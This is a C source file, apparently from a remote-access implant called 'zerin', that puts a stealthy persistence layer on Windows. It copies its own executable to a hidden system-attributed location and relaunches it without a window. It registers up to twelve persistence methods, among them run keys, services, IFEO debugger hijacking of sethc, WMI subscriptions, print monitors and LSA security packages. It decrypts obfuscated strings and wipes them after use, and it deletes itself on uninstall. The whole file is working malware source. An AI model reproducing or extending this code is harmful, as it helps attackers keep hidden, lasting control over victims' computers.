#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

#ifdef _WIN32
#include <shlobj.h>

static int marker_exists(void) {
    HKEY hkey;
    char marker_key[128], marker_val[64];
    obf_decrypt_to(OBF_SESSION_KEY_PATH, marker_key, sizeof(marker_key));
    obf_decrypt_to(OBF_MAINTENANCE_VAL, marker_val, sizeof(marker_val));
    if (RegOpenKeyExA(HKEY_CURRENT_USER, marker_key, 0, KEY_READ, &hkey) != ERROR_SUCCESS) {
        obf_wipe(marker_key, sizeof(marker_key));
        obf_wipe(marker_val, sizeof(marker_val));
        return 0;
    }
    DWORD type, size = 0;
    LONG r = RegQueryValueExA(hkey, marker_val, NULL, &type, NULL, &size);
    RegCloseKey(hkey);
    obf_wipe(marker_key, sizeof(marker_key));
    obf_wipe(marker_val, sizeof(marker_val));
    return (r == ERROR_SUCCESS);
}

static void marker_set(uint32_t methods) {
    HKEY hkey;
    char marker_key[128], marker_val[64];
    obf_decrypt_to(OBF_SESSION_KEY_PATH, marker_key, sizeof(marker_key));
    obf_decrypt_to(OBF_MAINTENANCE_VAL, marker_val, sizeof(marker_val));
    if (RegCreateKeyExA(HKEY_CURRENT_USER, marker_key, 0, NULL,
                         REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hkey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hkey, marker_val, 0, REG_DWORD,
                       (const BYTE *)&methods, sizeof(methods));
        RegCloseKey(hkey);
    }
    obf_wipe(marker_key, sizeof(marker_key));
    obf_wipe(marker_val, sizeof(marker_val));
}

static void marker_delete(void) {
    HKEY hkey;
    char marker_key[128], marker_val[64];
    obf_decrypt_to(OBF_SESSION_KEY_PATH, marker_key, sizeof(marker_key));
    obf_decrypt_to(OBF_MAINTENANCE_VAL, marker_val, sizeof(marker_val));
    if (RegOpenKeyExA(HKEY_CURRENT_USER, marker_key, 0, KEY_WRITE, &hkey) == ERROR_SUCCESS) {
        RegDeleteValueA(hkey, marker_val);
        RegCloseKey(hkey);
    }
    obf_wipe(marker_key, sizeof(marker_key));
    obf_wipe(marker_val, sizeof(marker_val));
}

/* ── Self-copy to hidden install location ─────────────────────────── */

static int ensure_directory(const char *path) {
    char tmp[MAX_PATH];
    strncpy(tmp, path, MAX_PATH - 1);
    tmp[MAX_PATH - 1] = '\0';
    for (char *p = tmp + 1; *p; p++) {
        if (*p == '\\') {
            *p = '\0';
            CreateDirectoryA(tmp, NULL);
            *p = '\\';
        }
    }
    return CreateDirectoryA(tmp, NULL) || GetLastError() == ERROR_ALREADY_EXISTS;
}

void persist_self_copy(zerin_config_t *cfg) {
    char current_path[MAX_PATH];
    char install_dir_path[MAX_PATH];
    char install_path[MAX_PATH];
    char base_dir[MAX_PATH];

    /* Get current exe path */
    if (!GetModuleFileNameA(NULL, current_path, MAX_PATH)) return;

    /* Resolve base directory from config */
    switch (cfg->install_dir) {
        case 0: /* %TEMP% */
            if (!GetTempPathA(MAX_PATH, base_dir)) return;
            /* GetTempPathA appends trailing backslash — remove it */
            { size_t len = strlen(base_dir);
              if (len > 0 && base_dir[len - 1] == '\\') base_dir[len - 1] = '\0'; }
            break;
        case 1: /* %LOCALAPPDATA% */
            if (FAILED(SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, base_dir)))
                return;
            break;
        case 2: /* %APPDATA% */
            if (FAILED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, base_dir)))
                return;
            break;
        case 3: /* %PROGRAMDATA% */
            if (FAILED(SHGetFolderPathA(NULL, CSIDL_COMMON_APPDATA, NULL, 0, base_dir)))
                return;
            break;
        case 4: /* %USERPROFILE% */
            if (FAILED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, base_dir)))
                return;
            break;
        default: /* Fallback to LOCALAPPDATA */
            if (FAILED(SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, base_dir)))
                return;
            break;
    }

    snprintf(install_dir_path, MAX_PATH, "%s\\%s", base_dir, cfg->install_subdir);
    snprintf(install_path, MAX_PATH, "%s\\%s", install_dir_path, cfg->install_filename);

    /* If already running from install location, nothing to do */
    if (_strnicmp(current_path, install_dir_path, strlen(install_dir_path)) == 0) {
        return;
    }

    /* Create install directory */
    ensure_directory(install_dir_path);

    /* Copy exe to install location */
    if (!CopyFileA(current_path, install_path, FALSE)) {
        return;
    }

    /* Set hidden + system attributes */
    SetFileAttributesA(install_path,
        FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

    /* Spawn the copy */
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));

    if (CreateProcessA(install_path, GetCommandLineA(), NULL, NULL,
                        FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        /* Exit current process — the copy will continue */
        ExitProcess(0);
    }
}

/* Helper: call a persist command with default args, return success/failure */
static int run_persist(command_handler_fn handler) {
    task_t t;
    task_result_t r;
    char cwd[MAX_PATH];
    int ok;
    memset(&t, 0, sizeof(t));
    memset(&r, 0, sizeof(r));
    GetCurrentDirectoryA(MAX_PATH, cwd);
    handler(&t, &r, cwd);
    ok = r.success ? 1 : 0;
    if (r.output) free(r.output);
    if (r.error_message) free(r.error_message);
    if (r.data) free(r.data);
    return ok;
}

void persist_auto_install(zerin_config_t *cfg) {
    uint32_t succeeded = 0;

    if (cfg->persist_methods == 0) return;
    persist_self_copy(cfg);   /* Copy to hidden location before registering persistence */
    if (marker_exists()) return;

    /* Bug 2: Acquire named mutex to prevent concurrent auto-install races */
    char mtx_name[64];
    obf_decrypt_to(OBF_PERSIST_MUTEX, mtx_name, sizeof(mtx_name));
    HANDLE hmtx = CreateMutexA(NULL, FALSE, mtx_name);
    obf_wipe(mtx_name, sizeof(mtx_name));
    if (!hmtx) return;
    if (WaitForSingleObject(hmtx, 15000) != WAIT_OBJECT_0) {
        CloseHandle(hmtx);
        return;
    }

    /* Re-check marker inside mutex (another instance may have just set it) */
    if (marker_exists()) {
        ReleaseMutex(hmtx);
        CloseHandle(hmtx);
        return;
    }

    /* Bug 7: Mask out admin-only methods when not elevated */
    uint32_t methods = cfg->persist_methods;
    if (!is_elevated())
        methods &= ~PERSIST_ADMIN_MASK;

    /* Only record methods that actually installed successfully */
    if ((methods & PERSIST_RUNKEY) && run_persist(cmd_persist_runkey))
        succeeded |= PERSIST_RUNKEY;
    if ((methods & PERSIST_SCHTASK) && run_persist(cmd_persist_schtask))
        succeeded |= PERSIST_SCHTASK;
    if ((methods & PERSIST_SERVICE) && run_persist(cmd_persist_service))
        succeeded |= PERSIST_SERVICE;
    if ((methods & PERSIST_STARTUP) && run_persist(cmd_persist_startup))
        succeeded |= PERSIST_STARTUP;
    if ((methods & PERSIST_LOGONSCRIPT) && run_persist(cmd_persist_logonscript))
        succeeded |= PERSIST_LOGONSCRIPT;
    if ((methods & PERSIST_SCREENSAVER) && run_persist(cmd_persist_screensaver))
        succeeded |= PERSIST_SCREENSAVER;
    if ((methods & PERSIST_IFEO) && run_persist(cmd_persist_ifeo))
        succeeded |= PERSIST_IFEO;
    if ((methods & PERSIST_BITS) && run_persist(cmd_persist_bits))
        succeeded |= PERSIST_BITS;
    if ((methods & PERSIST_COM) && run_persist(cmd_persist_com))
        succeeded |= PERSIST_COM;
    if ((methods & PERSIST_WMI) && run_persist(cmd_persist_wmi))
        succeeded |= PERSIST_WMI;
    if ((methods & PERSIST_PORTMON) && run_persist(cmd_persist_portmon))
        succeeded |= PERSIST_PORTMON;
    if ((methods & PERSIST_SSP) && run_persist(cmd_persist_ssp))
        succeeded |= PERSIST_SSP;

    /* Bug 1: Only set marker when at least one method succeeded.
     * If nothing succeeded, allow retry on next run. */
    if (succeeded != 0)
        marker_set(succeeded);

    ReleaseMutex(hmtx);
    CloseHandle(hmtx);
}

// ── Uninstall helpers ─────────────────────────────────────────────────

static void remove_runkey(void) {
    HKEY hkey;
    char subkey[128], val[64];
    obf_decrypt_to(OBF_RUN_KEY_PATH, subkey, sizeof(subkey));
    obf_decrypt_to(OBF_ZERIN_UPDATE, val, sizeof(val));
    if (RegOpenKeyExA(HKEY_CURRENT_USER, subkey, 0, KEY_WRITE, &hkey) == ERROR_SUCCESS) {
        RegDeleteValueA(hkey, val);
        RegCloseKey(hkey);
    }
    obf_wipe(subkey, sizeof(subkey));
    obf_wipe(val, sizeof(val));
}

static void remove_schtask(void) {
    char tn[64];
    obf_decrypt_to(OBF_ZERIN_MAINTENANCE, tn, sizeof(tn));
    char cmd[256];
    {
        char fmt[64];
        obf_decrypt_to(OBF_SCHTASKS_DELETE_FMT, fmt, sizeof(fmt));
        snprintf(cmd, sizeof(cmd), fmt, tn);
        obf_wipe(fmt, sizeof(fmt));
    }
    obf_wipe(tn, sizeof(tn));
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}

static void remove_service(void) {
    char svc_name[64];
    obf_decrypt_to(OBF_ZERIN_SVC, svc_name, sizeof(svc_name));
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) { obf_wipe(svc_name, sizeof(svc_name)); return; }
    SC_HANDLE svc = OpenServiceA(scm, svc_name, DELETE | SERVICE_STOP);
    if (svc) {
        SERVICE_STATUS ss;
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
    obf_wipe(svc_name, sizeof(svc_name));
}

static void remove_startup(void) {
    char path[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, path))) {
        char fname[64];
        obf_decrypt_to(OBF_ZERIN_UPDATE_EXE, fname, sizeof(fname));
        size_t plen = strlen(path);
        snprintf(path + plen, MAX_PATH - plen, "\\%s", fname);
        DeleteFileA(path);
        obf_wipe(fname, sizeof(fname));
    }
}

static void remove_logonscript(void) {
    HKEY hkey;
    char subkey[64], val[64];
    obf_decrypt_to(OBF_ENVIRONMENT, subkey, sizeof(subkey));
    obf_decrypt_to(OBF_LOGON_SCRIPT, val, sizeof(val));
    if (RegOpenKeyExA(HKEY_CURRENT_USER, subkey, 0, KEY_WRITE, &hkey) == ERROR_SUCCESS) {
        RegDeleteValueA(hkey, val);
        RegCloseKey(hkey);
    }
    obf_wipe(subkey, sizeof(subkey));
    obf_wipe(val, sizeof(val));
}

static void remove_screensaver(void) {
    HKEY hkey;
    char subkey[64], val[32], ssa[32], sst[32];
    obf_decrypt_to(OBF_DESKTOP_PATH, subkey, sizeof(subkey));
    obf_decrypt_to(OBF_SCRNSAVE, val, sizeof(val));
    obf_decrypt_to(OBF_SCREEN_SAVE_ACTIVE, ssa, sizeof(ssa));
    obf_decrypt_to(OBF_SCREEN_SAVE_TIMEOUT, sst, sizeof(sst));
    if (RegOpenKeyExA(HKEY_CURRENT_USER, subkey, 0, KEY_WRITE, &hkey) == ERROR_SUCCESS) {
        RegDeleteValueA(hkey, val);
        RegDeleteValueA(hkey, ssa);
        RegDeleteValueA(hkey, sst);
        RegCloseKey(hkey);
    }
    obf_wipe(subkey, sizeof(subkey));
    obf_wipe(val, sizeof(val));
    obf_wipe(ssa, sizeof(ssa));
    obf_wipe(sst, sizeof(sst));
}

static void remove_ifeo(void) {
    char ifeo[128];
    obf_decrypt_to(OBF_SETHC_IFEO, ifeo, sizeof(ifeo));
    /* Only delete the Debugger value, not the entire IFEO key.
     * The key itself may be used by other legitimate software. */
    HKEY hkey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, ifeo, 0, KEY_WRITE, &hkey) == ERROR_SUCCESS) {
        char dbg_buf[32];
        obf_decrypt_to(OBF_DEBUGGER, dbg_buf, sizeof(dbg_buf));
        RegDeleteValueA(hkey, dbg_buf);
        obf_wipe(dbg_buf, sizeof(dbg_buf));
        RegCloseKey(hkey);
    }
    obf_wipe(ifeo, sizeof(ifeo));
}

static void remove_bits(void) {
    char jn[64];
    obf_decrypt_to(OBF_ZERIN_TRANSFER, jn, sizeof(jn));
    char cmd[256];
    {
        char fmt[64];
        obf_decrypt_to(OBF_BITSADMIN_CANCEL_FMT, fmt, sizeof(fmt));
        snprintf(cmd, sizeof(cmd), fmt, jn);
        obf_wipe(fmt, sizeof(fmt));
    }
    obf_wipe(jn, sizeof(jn));
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}

static void remove_com(void) {
    char com_path[128];
    obf_decrypt_to(OBF_COM_CLSID_PATH, com_path, sizeof(com_path));
    /* Only delete the InProcServer32 subkey, NOT the parent CLSID key.
     * The parent CLSID may be shared by other software and deleting
     * it could corrupt the system COM registry. */
    RegDeleteKeyA(HKEY_CURRENT_USER, com_path);
    obf_wipe(com_path, sizeof(com_path));
}

static void remove_wmi(void) {
    char wmi_name[64];
    obf_decrypt_to(OBF_ZERIN_WMI, wmi_name, sizeof(wmi_name));
    char ps_prefix[128];
    obf_decrypt_to(OBF_WMI_PS_FMT, ps_prefix, sizeof(ps_prefix));
    char cmd[1024];
    snprintf(cmd, sizeof(cmd),
        "%s"
        "Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding "
        "| Where-Object { $_.Filter -match '%s' } | Remove-WmiObject; "
        "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
        "| Where-Object { $_.Name -eq '%s' } | Remove-WmiObject; "
        "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer "
        "| Where-Object { $_.Name -eq '%s' } | Remove-WmiObject\"",
        ps_prefix, wmi_name, wmi_name, wmi_name);
    obf_wipe(ps_prefix, sizeof(ps_prefix));
    obf_wipe(wmi_name, sizeof(wmi_name));
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 15000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}

static void remove_portmon(void) {
    char pm_base[128], pm_name[64];
    obf_decrypt_to(OBF_PRINT_MONITORS, pm_base, sizeof(pm_base));
    obf_decrypt_to(OBF_ZERIN_PORT, pm_name, sizeof(pm_name));
    char full_path[256];
    snprintf(full_path, sizeof(full_path), "%s\\%s", pm_base, pm_name);
    RegDeleteKeyA(HKEY_LOCAL_MACHINE, full_path);
    obf_wipe(pm_base, sizeof(pm_base));
    obf_wipe(pm_name, sizeof(pm_name));
}

static void remove_ssp(void) {
    HKEY hkey;
    char exe_path[MAX_PATH];
    GetModuleFileNameA(NULL, exe_path, MAX_PATH);

    char lsa_path[128], sec_pkg[64];
    obf_decrypt_to(OBF_LSA_PATH, lsa_path, sizeof(lsa_path));
    obf_decrypt_to(OBF_SECURITY_PACKAGES, sec_pkg, sizeof(sec_pkg));

    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, lsa_path, 0, KEY_READ | KEY_WRITE, &hkey) != ERROR_SUCCESS) {
        obf_wipe(lsa_path, sizeof(lsa_path));
        obf_wipe(sec_pkg, sizeof(sec_pkg));
        return;
    }

    DWORD type, size = 0;
    if (RegQueryValueExA(hkey, sec_pkg, NULL, &type, NULL, &size) != ERROR_SUCCESS ||
        type != REG_MULTI_SZ || size <= 2) {
        RegCloseKey(hkey);
        obf_wipe(lsa_path, sizeof(lsa_path));
        obf_wipe(sec_pkg, sizeof(sec_pkg));
        return;
    }

    char *data = (char *)calloc(size + 1, 1);
    if (!data) {
        obf_wipe(lsa_path, sizeof(lsa_path));
        obf_wipe(sec_pkg, sizeof(sec_pkg));
        RegCloseKey(hkey);
        return;
    }
    RegQueryValueExA(hkey, sec_pkg, NULL, NULL, (BYTE *)data, &size);

    // Rebuild without our entry
    char *out = (char *)calloc(size + 1, 1);
    if (!out) { free(data); RegCloseKey(hkey); return; }
    DWORD out_pos = 0;
    const char *p = data;
    while (*p) {
        size_t slen = strlen(p);
        if (strcmp(p, exe_path) != 0) {
            memcpy(out + out_pos, p, slen + 1);
            out_pos += (DWORD)(slen + 1);
        }
        p += slen + 1;
    }
    out[out_pos++] = '\0'; // double null

    RegSetValueExA(hkey, sec_pkg, 0, REG_MULTI_SZ, (BYTE *)out, out_pos);
    free(out);
    free(data);
    RegCloseKey(hkey);
    obf_wipe(lsa_path, sizeof(lsa_path));
    obf_wipe(sec_pkg, sizeof(sec_pkg));
}

int cmd_uninstall(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    bool elevated = is_elevated();

    // Remove user-level persistence (always)
    remove_runkey();
    remove_schtask();
    remove_startup();
    remove_logonscript();
    remove_screensaver();
    remove_bits();
    remove_com();

    // Remove admin-level persistence only when elevated
    if (elevated) {
        remove_service();
        remove_ifeo();
        remove_wmi();
        remove_portmon();
        remove_ssp();
    }

    // Remove marker
    marker_delete();

    /* Schedule self-deletion using two approaches for reliability:
     * 1. MoveFileEx with MOVEFILE_DELAY_UNTIL_REBOOT (guaranteed on reboot)
     * 2. cmd /c ping + del trick (immediate attempt after process exits) */
    char exe_path[MAX_PATH];
    GetModuleFileNameA(NULL, exe_path, MAX_PATH);

    /* Approach 1: Schedule deletion on next reboot (works even if file is locked) */
    MoveFileExA(exe_path, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);

    /* Approach 2: Try immediate deletion after a short delay */
    {
        char cmd[2048];
        char del_tmpl[128];
        obf_decrypt_to(OBF_SELF_DELETE, del_tmpl, sizeof(del_tmpl));
        snprintf(cmd, sizeof(cmd), del_tmpl, exe_path);
        obf_wipe(del_tmpl, sizeof(del_tmpl));

        STARTUPINFOA si; PROCESS_INFORMATION pi;
        memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
        memset(&pi, 0, sizeof(pi));
        CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        if (pi.hProcess) CloseHandle(pi.hProcess);
        if (pi.hThread) CloseHandle(pi.hThread);
    }

    result->success = true;
    result->output = _strdup(elevated
        ? "OK: all methods removed, cleanup scheduled"
        : "OK: user-level removed (admin skipped), cleanup scheduled");
    return 0;
}

#else
// Non-Windows stubs
void persist_self_copy(zerin_config_t *cfg) { (void)cfg; }
void persist_auto_install(zerin_config_t *cfg) { (void)cfg; }
int cmd_uninstall(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    result->success = false;
    result->error_message = _strdup("Not supported on this platform");
    return -1;
}
#endif
